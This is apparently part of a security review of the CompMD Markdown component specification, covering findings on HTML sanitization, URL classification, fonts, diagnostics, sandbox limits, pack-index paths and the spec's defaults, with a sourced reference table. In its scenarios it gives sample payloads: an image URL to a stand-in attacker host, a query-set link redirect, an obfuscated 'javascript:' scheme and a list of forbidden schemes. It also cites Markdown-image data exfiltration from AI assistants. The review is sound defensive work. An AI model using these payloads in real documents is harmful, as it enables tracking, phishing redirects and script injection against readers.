- **Proposed change.** *A link to another origin opens outside the host's own view (a new browsing context with no opener and no referrer, or the system's browser); a processor MUST NOT navigate the page that holds the host's interface on a document's link.* *A URL of the host's scheme written by a document is untrusted input: loading one as an image MUST have no effect but returning a file, and a link that acts is confirmed by the host as a component's action is (L1955).*
- **Confidence:** likely (1 and 3 depend on the host; the spec gives it nothing to go by).

#### S-19 (medium, class a). "Raw HTML from a document its user doesn't trust" names a second kind of trust that is defined nowhere

- **Text.** §2.3 L143: "A processor MUST NOT render raw HTML from a document its user doesn't trust; by default it sanitizes it with an allowlist like GitHub's (… ) or shows it as text."
- **Problems.** (1) §15 knows trust of packs only, and says "a document can never raise one"; here a document can be trusted by "its user", by a means not given, and then its HTML, scripts included, renders in the host's page. (2) "like GitHub's" is not a list: `id`, `name`, `class`, `style`, `target`, `srcset`, `width` are undecided. (3) Nothing on how to sanitize: filters that rewrite strings are where mutation XSS lives [MXSS], and Markdown renderers keep shipping script execution from a document [MD-CVE].
- **Proposed change.** Give the allowlist as the list (elements and attributes; the URL rule of L1926 for `href` and `src`; `id` and `name` as S-10). *A processor builds elements from the parsed HTML; it never passes a document's HTML text to the page.* Define the other case or delete it: *unsanitized HTML is a host's choice for its own documents, set in its configuration, as every origin is.* Add a conformance set of vectors.
- **Confidence:** certain.

#### S-20 (medium, class b). "Relative" decides whether a reader is asked, and nothing says how a URL is classified

- **Text.** L1926: a URL renders "only when it is relative or uses `https:`, `http:` or `mailto:`". L1964: "Images with a relative URL (the document's own files, a pack's) … need no question". L904: the scheme rule applies "when an interpolation comes before the URL's first `:`, `/`, `?` or `#` as written", and "`/`, `?` and `#` are kept" in what is interpolated.
- **Scenarios.** `![](//t.evil.example/p.gif)` has no scheme; a check that reads "no scheme, so relative, so the document's own file" loads it with no question. `[x](/{{md.input.next}})` with `next` set from the URL query (L1309) to `/evil.example/login` renders `//evil.example/login`: the interpolation comes after the first `/`, so the rule at L904 doesn't look at it. Tabs and line breaks inside a scheme (`java&#9;script:`) are removed by a browser's parser and not by a string compare [URL-PARSE].
- **Also:** `http:` is allowed for images, `file` params (L584) and a permissive pack's pages (L672), which a network attacker reads and changes.
- **Proposed change.** *A processor classifies a URL after expansion, by parsing it as a browser does against the document's base: it is the document's own only when the result is under the document's root or its pack's; anything else is remote and is asked about by its origin.* *A link whose expanded URL leaves the origin its written text named is W109.* Consider `https:` only for images and files by default, `http:` an opt-in.
- **Confidence:** likely.

#### S-21 (medium, class b). A document's content may differ by date, by input and by data, and inputs can be set by whoever makes the link

- **Text.** L1309: "An input's value comes from whoever runs the processor (a command-line argument, a URL query, a host)". L983: `md.today()`. §4.5 L278 and §14: a plain renderer shows both branches of an `if`.
- **Scenario.** A shared document shows a harmless page when its author's reviewer opens it, and another when opened with `?audience=finance`, or after a date, or when `host:current-user` has a certain role: different links, a different bank account in an invoice. The link Mallory sends sets the inputs. Nothing marks that the content is conditional.
- **Proposed change.** Guidance: *a processor that takes input values from a link SHOULD show that it did, and SHOULD offer the defaults*; *a host that reviews documents reviews the source, in which both branches show.* Say in §8.7 that input values from outside are untrusted (they are type-checked, which is good).
- **Confidence:** certain that the text allows it; it is a design property more than a flaw.

### Low

#### S-22 (low, class c). A document's font is declared on the host's page by a name the author picks

L1550: the name "is a name like a component's, and the document's". L1555: "an HTML processor declares each as a CSS `@font-face`". L1802 removes clashes between documents, not with the host. A font named as the host's own web font (`inter`) can stand in for it on the page, and a font can draw any glyph for any character, so the host's own labels read differently. **Change:** *a processor prefixes the families it declares on a page it shares.* Confidence: unsure (depends on the order browsers resolve two faces of one family).

#### S-23 (low, class b). What is reviewed as plain Markdown is not what runs

The degradation contract keeps every construct visible, which is better for review than MDX or HTML. What a reviewer on GitHub still can't see: the code or content behind an import by range (a `compmd` pack can change text, links and images with no code); which branch shows (S-21); what a positioned or coloured box covers (L1468: "It is drawn over them"), since source order is the plain order (L1457); link reference definitions (CommonMark shows nothing of them, and they take interpolation, L883); and bidirectional or invisible characters in a param list, a frontmatter value or an expression ("Bare values and strings may hold any Unicode text", L200) [TROJAN]. **Change:** a warning for bidi controls and invisible characters outside text content; say in §14 that the contract is for reading, and list what a review must look at apart from the rendering.

#### S-24 (low, class b). Diagnostics carry text from untrusted code and from files

L662: `fail(message)` becomes W118 "with `message`"; L1247: F024 "with the host's message"; L1279: F026 "at the line and column inside the data file". A message from a sandbox shown in an editor's own panel is the pack speaking in the editor's voice ("Run this command to fix …"), and in a terminal it may hold escape sequences. A parse error that quotes a file tells a document's author what is in a file the processor could read and the author couldn't (with S-2). **Change:** *a message from component code is shown as that component's, as plain text, with control characters removed; a diagnostic about a file a document named quotes nothing of the file to anyone but the processor's user.*

#### S-25 (low, class a). "Can be stopped" is a SHOULD that one major browser engine can't keep

L1936: "**Can be stopped**: a processor SHOULD stop a component that runs too long". R46 is honest: "a frame that keeps running and never yields, which WebKit can't stop". The rule's title promises what its body and the companion take back [WEBKIT-SI]. **Change:** title it "Is stopped where the platform can", move R46's sentence into §15, and name memory.

#### S-26 (low, class b). The grammar of "a CSS color" and "a CSS border" isn't given

L1558: "**Colors** and **borders** take CSS syntax." L1559: "a value outside its grammar is F009, so no param can pass raw CSS through." Gradients are specified part by part (L1505), and that paragraph is the model. For colours and borders the grammar is whatever a validator thinks CSS is this year (`color-mix()`, relative colours, `var()`, `light-dark()`). **Change:** the same character rule as gradients for every CSS-valued param (no quote, backslash, `;`, braces, `url(`, `var(`, comment), and a list of the colour functions taken.

#### S-27 (low, class a). A strict component's confirmed page gets browser features the reader wasn't shown

L1946: the page "gets only the features of section 7.4's list the component names", among them `clipboard-write` and `web-share` (L672). The confirmation shows a URL. A page of any `https:` site then writes the clipboard on the reader's next click in it [PERMPOL]. **Change:** a strict component's page gets no feature, or the question lists them.

#### S-28 (low, class b). The pack index: paths aren't constrained, and two chances are missed

`entry.schema.json` has `"version": { "type": "string" }` and unconstrained strings for `demo.path`, `preview` and `previews`, which become parts of a URL under the root (R85) and of a path a builder reads in a tarball. A pack's `compmd.preview: "../../x"` is the pack author's. **Change:** patterns in the schema (a semver; a relative path with no `..`, no leading `/`, no scheme), and the same sentence in R24-27 for every path in the `compmd` object. **Missed chances:** an entry is "written once" (R140) with the tarball's integrity, so it is a second witness of a version's hash: *a host MAY check a registry's integrity against the index's entry.* And `withdrawn` (R141) is the only place a host could learn that a version it keeps was unpublished for malware: *a host SHOULD drop a kept version its registry no longer lists or the index marks withdrawn.* Today a kept tarball is served for good (R44).

#### S-29 (low, class c). A pack's grammars are run by tools that aren't sandboxes

R23: "A grammar is data: a tool that uses it runs it where it would run the pack's code." A TextMate grammar is backtracking regexes and a tree-sitter grammar is WebAssembly; an editor that loads either from a pack a document imports runs it in the editor. The sentence is right and is a MUST in effect, written as a remark. **Change:** make it a requirement, and say a grammar from a pack is used only after its user chose the pack.

#### S-30 (low, class b). Smaller gaps

- **Compiling source.** L747: "Where and how a processor compiles (in a sandbox, on a server, ahead of time) is its own choice." A compiler given hostile source is a parser under attack; say a server compiles with the limits of S-15.
- **Kept input values.** L1309: "Where values are kept between renders is the processor's business." Say they are kept per document, so one document doesn't read another's.
- **Relative means remote when the document is.** L1964: relative images "need no question". When a host opens a document by URL from another origin, its relative images, data and imports are fetches to that origin by the reader. Say which party a relative URL may be fetched by.
- **A value that is `..`.** L1264: an interpolated value "cannot add `/`, `..`". Percent-encoding doesn't change `..`; say that a value equal to `.` or `..` is refused (the root rule still holds, L1199).
- **Symbolic links** under a root aren't mentioned (L1199).
- **Export.** A document written out as HTML (L1801) carries its remote images to readers who were never asked; say an export keeps the answers out, or inlines what was allowed.
- **`@compmd` and `@comp-markdown`.** The reserved scope and the scope the project publishes under differ by a few letters, which invites look-alike scopes. A note in R18.

## 3. Defaults and usability

The maintainer's principle (usable defaults, stricter settings as easy opt-ins, no false sense of security) is kept in most places. Where it isn't:

**Promises more than the mechanism gives**

| Where | The promise | What holds |
| --- | --- | --- |
| L1933, L1951, L1957, L1958, L442 | "no way out", "can't reach the reader's data" | no API to send with; channels a browser leaves open; one closed only by the host's own page policy (S-3) |
| L1945 | the reader confirms "the URL" | the reader opens a channel to a site (S-6) |
| L1932 | "Sees only what the host contract gives it" | sees what its sandbox-mates are given (S-7) |
| L1936 | "Can be stopped" | not in WebKit; not for memory (S-25) |
| R41 | "Nothing in the pack is used that the tarball's hash doesn't cover" | the hash is the registry's own word (S-12) |
| L1956 | "the reader sees only what they may see" | and so does whoever the document sends it to (S-1) |
| L1559 | "no param can pass raw CSS through" | true for gradients; for colours and borders it rests on a grammar not given (S-26) |
| L1914 | "The processor's configuration sets the level of each pack" | a default configuration may give packs a level too (the embeds' design, decision 16, gives CompMD's own embed packs permissive by default); the spec's table says a pack the configuration "gives no other level" is strict. Say that a processor's built-in defaults are configuration, and must be listed where a host can see them |

**Friction with little benefit**

- **One question per origin, per kind of thing** (S-13) is the costliest prompt in the spec and the weakest: it asks the reader to judge an origin, which says little, and it is answered by habit. A single switch per document, "load remote content", with the origins listed under it, protects as much with one decision. The strong protection is S-1's rule (private data never goes into a fetched URL), which needs no prompt at all.
- **The strict component's page question** (L1945) shows a full URL that most readers can't judge. With S-6 fixed by stopping the component, the question could show the site's name only, as the facade already does.
- **`integrity` needs an exact version and a hash an author writes by hand** (L363, L376). Almost nobody will. A host-side record of first-seen hashes (S-12) gives most of the benefit with none of the work.
- **F031 for an input a component can change** (L1262) is a real protection that S-7 can void; if the shared sandbox stays, the rule costs authors something and holds little.

**Good defaults to keep as they are:** strict by default; no origin by default; the host fetches packs, not the reader's browser; no `Referer`, no credentials; `autoplay` never; a deny list said not to be a safety feature (L442).

**"MUST NOT refuse a grant its configuration states explicitly"** (L1912) is defensible, and its reason (a host refused a narrow grant makes the pack trusted) is right. It needs one companion: a processor SHOULD say, when it starts, which grants are wide (`https:`, every origin, `host` to a pack by name alone), so the cost is said where it takes effect and not only where it is offered.

## 4. What is done well

1. **Trust comes from configuration only**, "never a document or a reader prompt" (L1912, L1938). No prompt can raise a level. This is the lesson of every permission-prompt system, applied.
2. **Three levels with a narrow middle**, and the stated reason for it (L1912): a host that can't grant one thing grants everything.
3. **Trusted is never a registry package** (L1920, L446), and `@compmd/*` and ambient names never resolve on a registry (L427, L438). This closes name substitution for the levels that matter most.
4. **"A release is the pack it was imported as"** (L437): a tarball can't arrive under another pack's name and take its trust.
5. **A document never names a registry, and neither does a pack** (R50, R38).
6. **URL schemes are an allowlist** with `javascript:`, `data:`, `blob:`, `file:` and `vbscript:` forbidden even to a host (L1926), and interpolation can't make a scheme (L904).
7. **`compmd` definitions run no code** (L1924), and interpolated text is never parsed again (L890, L1925). There is no template injection.
8. **Layout is a closed vocabulary** (L1559); gradients are validated part by part with `url()` and `var()` refused (L1505); `rotate` is capped at 15 degrees (L1557); fonts are files, "never from a URL" (L1537).
9. **Expressions:** CEL without `bytes`, `type()`, protobuf or encoders; a step bound that counts string and list growth (L1012); RE2 syntax with literal patterns only (L960); function recursion refused (L838); frontmatter without tags, anchors, aliases or duplicate keys (L106).
10. **F031 and the reasoning behind it** (L1261-1265): `md.data` can't go into a `from`, a component-settable input can't either, the scheme and host are literal, and a value can't add a path segment or a parameter. This is the right idea; S-1 asks for it in more places.
11. **`file` params give a file, never its address** (L584, L669), `open` acts only on the reader's click and only for the use's own param (L670), and `read: false` gives details only.
12. **A page in a component's box is made by the processor, outside the sandbox** (L1942), with its own origin, no top navigation, and no `autoplay` (L1946).
13. **Privacy thinking is ahead of the field:** the host fetches packs; no credentials and no referrer on document fetches (L1966); shared caches (L1967); the registry companion even notes that download counts tell a publisher something (R54).
14. **The index:** "Listing grants no trust" (R152), the builder runs no pack code (R148), a client never adds an import on its own (R157), entries are immutable with `withdrawn` kept (R140-141).
15. **Honesty where it exists:** the fake prompt in a component's own box (L1951), the wide network entry (L1940), WebKit (R46). S-3 asks for the same honesty in three more sentences.
16. **Diagnostics are specified as data** (§10.5), and plain text for a search index leaves interpolated values out (L1908), so data doesn't leak into previews and indexes.

## 5. Questions for the author, and what I couldn't assess

**Questions**

1. Is a document written by someone other than the reader, in a host that offers `host:` data, in scope for version 1? If yes, S-1 is the finding to settle first; if no, the spec should say that `host:` sources are for a host's own documents.
2. Where does a processor's configuration come from in an editor and a command line, and may a project carry it (S-9)?
3. Is a grant above strict meant to follow a pack through every future version (S-4)? Was pinning grants weighed and set aside for usability?
4. In a shared sandbox, are `@compmd/core`'s input components drawn where strict code runs (S-7)?
5. While a strict component's confirmed page shows, does the component's code keep running (S-6)? The embeds' design says its frame "stays in the box, hidden, and keeps its state".
6. Is the reader's answer about an origin per document or for the whole host (S-13)?
7. What does "a document its user doesn't trust" (L143) mean, and how is that trust given (S-19)?
8. Does the ban on anchors and aliases hold for `.yaml` data files (S-15)?
9. Should the spec carry the host's page requirements (`frame-src`, a separate origin for packs' files, headers) as normative text for the browser case, or stay silent on "how it is built" (L1930)? The review's view: the guarantees can't be stated without them.
10. Is `http:` for images, files and a permissive pack's pages wanted (S-20)?

**Not assessed**

- Any implementation: whether `@compmd/sandbox`, the processor or the hosts do what the designs say. Several findings may already be handled in code; they are findings about the spec.
- The other design documents (`sandbox-protocol.md`, `files-in-the-sandbox.md`, `remote-images.md`, `packs-from-a-registry.md`, `hosting.md` beyond one grep). They may settle some questions above.
- The JSON Schemas beyond `entry.schema.json`'s string constraints, and `conformance/`.
- Browser behaviour was taken from documentation and the project's own design notes, not tested: in particular whether each engine applies `frame-src` to `srcdoc` frames, and how two `@font-face` rules of one family resolve (S-22).
- The CEL profile's exact cost in any CEL library, and RE2's limits in each implementation language.
- Legal and terms-of-service questions about embeds.

## Sources

All accessed 2026-12-18. Each has how far it was checked: **F**, the page was fetched and says this; **S**, from search results only, the page not opened; **M**, from the reviewer's own knowledge, the URL not fetched again. A finding that rests only on an M source says "likely", not "certain", for that part.

| Tag | What it supports | Source | Checked |
| --- | --- | --- | --- |
| CSP-NAV | `navigate-to` was never shipped and was removed from CSP3 in 2022; the current draft's navigation directives are `form-action` and `frame-ancestors` only; a frame's own navigation carries data out | https://w3c.github.io/webappsec-csp/ ; https://bugzilla.mozilla.org/show_bug.cgi?id=1793560 ; https://github.com/WICG/fenced-frame/blob/master/explainer/README.md ("the navigation url can carry bits of information out") | F (draft, explainer), S (removal) |
| WEBRTC | CSP3 defines a `webrtc` directive; no shipping browser could be verified to enforce it (Firefox and WebKit bugs open) | https://w3c.github.io/webappsec-csp/#directive-webrtc ; https://github.com/w3c/webappsec-csp/issues/92 ; https://bugzilla.mozilla.org/show_bug.cgi?id=1783489 ; https://bugs.webkit.org/show_bug.cgi?id=255651 | F (spec), S (bugs) |
| SANDBOX | `allow-scripts` with `allow-same-origin` lets a document remove its sandbox; popups and forms without their flags fail; downloads need `allow-downloads` | https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe | F |
| ISO | Chrome puts sandboxed frames in a process apart from their parent on desktop since 127, not fully on Android | https://chromium.googlesource.com/chromium/src/+/main/docs/process_model_and_site_isolation.md | F |
| WEBKIT-SI | WebKit's site isolation was unfinished ("step 2") in January 2025, and no release enabling it was found by this date; Firefox doesn't isolate same-site sandboxed frames | https://docs.webkit.org/Deep%20Dive/SiteIsolation.html ; https://bugzilla.mozilla.org/show_bug.cgi?id=961689 | F, S |
| SPECTRE | "any data which flows into a process hosting a given origin is legible to that origin" | https://www.w3.org/TR/post-spectre-webdev/ | F |
| PM | check a message's `source` and `origin`; an opaque origin is the string `null`, so only the source window identifies a sender; any window can post to a window it can name | https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage | F (guidance), M (cross-frame naming) |
| PERMPOL | features default to `self` or `*`; a frame gets a `self` feature only by `allow=` | https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Permissions_Policy | F (model), M (which features) |
| BITB | a page that draws a browser window inside the page to spoof a domain | https://mrd0x.com/browser-in-the-browser-phishing-attack/ | F |
| FULLSCREEN | browsers show an origin notice on entering fullscreen | no source fetched | M |
| GH-SAN | GitHub sanitizes HTML, removing scripts, inline styles, `class` and `id`; images go through an anonymizing proxy (Camo). The `user-content-` prefix on ids is GitHub's production behaviour and is not in the public allowlist file | https://github.com/github/markup/blob/master/README.md ; https://github.com/gjtorikian/html-pipeline/blob/v2.14.3/lib/html/pipeline/sanitization_filter.rb ; https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/about-anonymized-urls | F; M for the prefix |
| CLOBBER | an element's `id` or `name` becomes a property of `window` and `document` | https://portswigger.net/web-security/dom-based/dom-clobbering | M |
| MXSS | sanitizer and browser parsing HTML differently gives XSS (DOMPurify bypasses 2019 to 2024; Joplin CVE-2025-24028) | https://nvd.nist.gov/vuln/detail/CVE-2025-24028 | S, M |
| MD-CVE | Markdown renderers that ran script from a document: Typora CVE-2023-2317, Mermaid CVE-2025-54881 (labels to `innerHTML`), Markdown Preview Enhanced CVE-2026-11422 | https://starlabs.sg/advisories/23/23-2317/ ; https://nvd.nist.gov/vuln/detail/CVE-2025-54881 ; https://nvd.nist.gov/vuln/detail/CVE-2026-11422 | S |
| LLM-IMG | data sent out through a rendered Markdown image's URL in ChatGPT (2023), GitHub Copilot Chat (2024), GitLab Duo (2025); fixes were a URL check before rendering, or not rendering images to other domains | https://simonwillison.net/tags/markdown-exfiltration ; https://www.legitsecurity.com/blog/remote-prompt-injection-in-gitlab-duo ; https://www.tenable.com/security/research/tra-2025-06 | S |
| ECHOLEAK | CVE-2025-32711: zero-click exfiltration from Microsoft 365 Copilot; an allowlist of image domains was bypassed through one of the allowed domains | https://arxiv.org/html/2509.10540v1 | S |
| MAIL-IMG | mail clients proxy or preload remote images (Gmail since 2013; Apple Mail Privacy Protection, 2021) | https://support.apple.com/guide/iphone/use-mail-privacy-protection-iphf084865c7/ios | M |
| FATIGUE | most permission prompts in desktop Chrome are ignored or dismissed (CHI 2024, Google) | https://research.google/pubs/websites-need-your-permission-too-user-sentiment-and-decision-making-on-web-permission-prompts-in-desktop-chrome/ | S |
| TROJAN | CVE-2021-42574, bidirectional control characters reorder what a reviewer sees; CVE-2021-42694, homoglyphs | https://trojansource.codes/ | F |
| FIGMA | Realms-shim escapes disclosed September 2019, replaced by QuickJS in WebAssembly; plugin frames have a `null` origin; `networkAccess.allowedDomains` is enforced by the platform | https://www.figma.com/blog/an-update-on-plugin-security/ ; https://developers.figma.com/docs/plugins/making-network-requests/ | F |
| VSC-WT | Restricted Mode turns off tasks, debugging, some workspace settings and extensions until a folder is trusted; webviews start from a deny-all policy | https://code.visualstudio.com/docs/editing/workspaces/workspace-trust ; https://code.visualstudio.com/api/extension-guides/webview | F |
| JUPYTER | a notebook's trust is a signature kept per user; "untrusted HTML is sanitized, and untrusted JavaScript is never executed" | https://jupyter-server.readthedocs.io/en/latest/operators/security.html | F |
| OBSIDIAN | "Obsidian cannot reliably restrict plugins to specific permissions or access levels" | https://obsidian.md/help/plugin-security | F |
| MDX | "MDX is a programming language. If you trust your authors, that's fine. If you don't, it's unsafe."; Markdoc separates code from content | https://mdxjs.com/docs/getting-started/ ; https://markdoc.dev/docs/faq | F |
| DENO | no access by default; grants as narrow as one host (`--allow-net=example.com`) | https://docs.deno.com/runtime/fundamentals/security/ | F |
| PLATFORM-UI | platforms draw confirmations in their own interface, extensions in a worker or frame (Shopify, Google Workspace) | no source fetched | M |
| UC-DOMAIN | user content served from a separate registrable domain | https://security.googleblog.com/2012/08/content-hosting-for-modern-web.html ; https://publicsuffix.org/list/ | M |
| ES, UAP | event-stream (2018, a new maintainer's dependency), ua-parser-js (2021, account hijack) | https://blog.npmjs.org/post/180565383195/details-about-the-event-stream-incident | M |
| SHAI | Shai-Hulud worm (September 2025, over 500 packages) and its second wave (November 2025); 2026: axios (March), the TanStack wave (May, published through the legitimate OIDC pipeline), ChainDrop (August, thousands of versions within hours) | https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem ; https://securitylabs.datadoghq.com/articles/shai-hulud-2.0-npm-worm/ ; https://unit42.paloaltonetworks.com/monitoring-npm-supply-chain-attacks/ ; https://stepsecurity.io/blog/chaindrop-npm-worm | S, F (Unit 42) |
| POLYFILL | polyfill.io: the domain was sold in February 2024 and served injected code by June | https://sansec.io/research/polyfill-supply-chain-attack | M |
| NPM-SIG | registry signatures are ECDSA over `name@version:integrity` and "protect against an attacker controlling a registry mirror or proxy"; the keys are served by the registry itself | https://docs.npmjs.com/about-registry-signatures | F |
| NPM-PROV | trusted publishing (OIDC) and provenance; a published version can't change and its number is never reused | https://docs.npmjs.com/trusted-publishers ; https://docs.npmjs.com/generating-provenance-statements ; https://docs.npmjs.com/policies/unpublish | F |
| COOLDOWN | a minimum release age: pnpm `minimumReleaseAge` (on by default, one day), npm `min-release-age`, Yarn `npmMinimalAgeGate`, Renovate `minimumReleaseAge` | https://pnpm.io/settings/dependency-resolution ; https://docs.npmjs.com/cli/v11/using-npm/config ; https://docs.renovatebot.com/key-concepts/minimum-release-age/ | F (pnpm, npm), S |
| DEPCONF | dependency confusion (Birsan, 2021); the answer is a scope mapped to its registry | https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610 ; https://docs.npmjs.com/cli/v11/using-npm/scope | M |
| SRI | Subresource Integrity; import-map `integrity` for modules in Chrome 127 and Safari 18 | https://www.w3.org/TR/SRI/ ; https://caniuse.com/mdn-html_elements_script_type_importmap_integrity | M, S |
| CEL | Kubernetes bounds CEL by an estimated cost when a rule is written and by a runtime budget | https://kubernetes.io/docs/reference/using-api/cel/#resource-constraints | S |
| RE2 | RE2 and Go's `regexp` refuse a counted repetition above 1000 and bound a program's size; Rust's `regex` has `size_limit`; JavaScript has no native linear-time engine | https://pkg.go.dev/regexp/syntax ; https://docs.rs/regex/latest/regex/struct.RegexBuilder.html#method.size_limit | S, M |
| YAML | alias expansion (SnakeYAML CVE-2017-18640, Symfony CVE-2026-45304) and deep nesting (yaml-rust RUSTSEC-2018-0006) as denial of service | https://rustsec.org/advisories/RUSTSEC-2018-0006.html ; https://symfony.com/cve-2026-45304 | S |
| SSRF | refuse link-local and private addresses, IPv6 forms included; connect to the address that was checked; don't follow redirects | https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html | F |
| PDF-SSRF | HTML-to-PDF renderers fetching what a document names (wkhtmltopdf CVE-2022-35583) | https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Document_and_Media_Rendering_Cheat_Sheet.html | S |
| TAR | node-tar CVE-2021-32803, CVE-2021-32804, CVE-2021-37701: symlinks and absolute paths in a tarball write outside it; npm itself extracts no symlinks | https://github.blog/security/vulnerability-research/github-security-update-vulnerabilities-tar-npmcli-arborist/ ; https://nvd.nist.gov/vuln/detail/CVE-2021-32804 | S |
| ELECTRON | "Disable or limit navigation" ("Navigation is a common attack vector"); "Do not use `shell.openExternal` with untrusted content" | https://www.electronjs.org/docs/latest/tutorial/security | F |
| URL-PARSE | a browser's URL parser removes tabs and line breaks and reads `//host` as another origin | https://url.spec.whatwg.org/ | M |
| STTF | text fragments: top-level pages only, on user activation | https://wicg.github.io/scroll-to-text-fragment/#security-and-privacy | F |

Two things the research changed in this review: a registry signature or a provenance attestation does not help against a release published through the publisher's own pipeline (the TanStack wave, May 2026), so S-12 puts first-seen hashes and a release age before them; and whether `dist.unpackedSize` is checked by the registry couldn't be verified, so S-16 treats it as a number someone else wrote.

The use of text fragments in links (§2.3, L141) was checked against STTF and raises no finding: the browser's own limits apply.
